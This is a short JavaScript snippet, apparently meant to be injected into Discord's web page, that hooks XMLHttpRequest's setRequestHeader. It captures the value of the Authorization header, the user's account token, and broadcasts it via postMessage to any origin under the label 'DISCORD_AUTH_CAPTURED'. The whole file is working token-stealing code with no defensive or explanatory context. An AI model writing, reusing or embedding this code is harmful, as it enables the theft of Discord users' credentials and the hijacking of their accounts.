(() => {
  const original = XMLHttpRequest.prototype.setRequestHeader;

  XMLHttpRequest.prototype.setRequestHeader = function (k, v) {
    try {
      if (typeof k === "string" && k.toLowerCase() === "authorization") {
        window.postMessage(
          { type: "DISCORD_AUTH_CAPTURED", authorization: v },
          "*"
        );

        XMLHttpRequest.prototype.setRequestHeader = original;
      }
    } catch (e) {
    }

    return original.apply(this, arguments);
  };
})();
